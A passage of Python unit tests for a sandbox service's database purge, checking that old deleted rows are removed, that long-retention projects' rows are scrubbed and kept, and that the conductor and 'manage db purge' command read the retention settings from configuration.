    db.template_create(ctx, {"id": "t", "name": "t", "project_id": "p1", "engine": "fake", "status": "active"})
    for sid, project, age in (("mpp-new", MPP, 1), ("mpp-40", MPP, 40), ("mpp-800", MPP, 800), ("p1-40", "p1", 40),
                              ("none-40", None, 40)):
        _row(ctx, sid, project, age)
    keep = {"keep_projects": [MPP], "keep_before": now - dt.timedelta(days=731)}
    assert db.purge(ctx, now - dt.timedelta(days=30), **keep) == {"sandboxes": 3, "templates": 0, "scrubbed": 1}
    assert _left(ctx, ("mpp-new", "mpp-40", "mpp-800", "p1-40", "none-40")) == {"mpp-new", "mpp-40"}
    row = db.sandbox_get(ctx, "mpp-40", include_deleted=True)
    assert {k: row[k] for k in ("host", "project_id", "template_id", "vcpus", "status")} == \
        {"host": "node1", "project_id": MPP, "template_id": "t", "vcpus": 1, "status": "deleted"}
    assert all(row[k] is None for k in ("name", "metadata", "decision", "volumes", "fault", "timings", "ip_address",
                                        "floating_ip_address", "network_id", "port_id")), row
    assert row["deleted_at"] is not None
    assert db.sandbox_get(ctx, "mpp-new", include_deleted=True)["name"] == f"{SECRET}-name"   # within 30 days
    assert db.purge(ctx, now - dt.timedelta(days=30), **keep) == {"sandboxes": 0, "templates": 0, "scrubbed": 0}
    assert db.purge(ctx, now - dt.timedelta(days=30)) == {"sandboxes": 1, "templates": 0}       # nothing listed


def test_the_purge_keeps_a_listed_row_that_holds_a_floating_ip_as_it_is():
    ctx = context.get_admin_context()
    db.template_create(ctx, {"id": "t", "name": "t", "project_id": "p1", "engine": "fake", "status": "active"})
    _row(ctx, "mpp-fip", MPP, 40, floating_ip_id="fip-1", floating_ip_address="198.51.100.7")
    keep = {"keep_projects": [MPP], "keep_before": db._now() - dt.timedelta(days=731)}
    assert db.purge(ctx, db._now() - dt.timedelta(days=30), **keep)["scrubbed"] == 0
    row = db.sandbox_get(ctx, "mpp-fip", include_deleted=True)
    assert row["floating_ip_address"] == "198.51.100.7"      # the reconciler's record, left to it


def test_the_conductor_and_manage_purges_take_the_list_from_the_configuration(capsys, monkeypatch):
    from sandredu.cmd import manage
    from sandredu.conductor.manager import ConductorManager
    from tests.unit.test_manage import _Reparse

    ctx = context.get_admin_context()
    db.template_create(ctx, {"id": "t", "name": "t", "project_id": "p1", "engine": "fake", "status": "active"})
    for sid, project, age in (("mpp-40", MPP, 40), ("mpp-700", MPP, 700), ("mpp-732", MPP, 732), ("p1-40", "p1", 40)):
        _row(ctx, sid, project, age)
    c = ConductorManager(host="ctl", placement=None, agent=None, service_project_id="svc", service_user_id="u")
    assert db.long_retention_keep() == {}
    CONF.set_override("long_retention_projects", [MPP], group="agent")
    assert c.purge_deleted() == {"sandboxes": 2, "templates": 0, "scrubbed": 2}
    ids = ("mpp-40", "mpp-700", "mpp-732", "p1-40")
    assert _left(ctx, ids) == {"mpp-40", "mpp-700"}
    CONF.set_override("long_retention_days", 365, group="agent")
    monkeypatch.setattr(manage.logging, "register_options", lambda conf: None)
    monkeypatch.setattr(manage.logging, "setup", lambda conf, name: None)
    monkeypatch.setattr(manage, "CONF", _Reparse(CONF))
    assert manage.main(["db", "purge", "--before-days", "30"]) == 0
    assert json.loads(capsys.readouterr().out) == {"sandboxes": 1, "templates": 0, "scrubbed": 0}
    assert _left(ctx, ids) == {"mpp-40"}
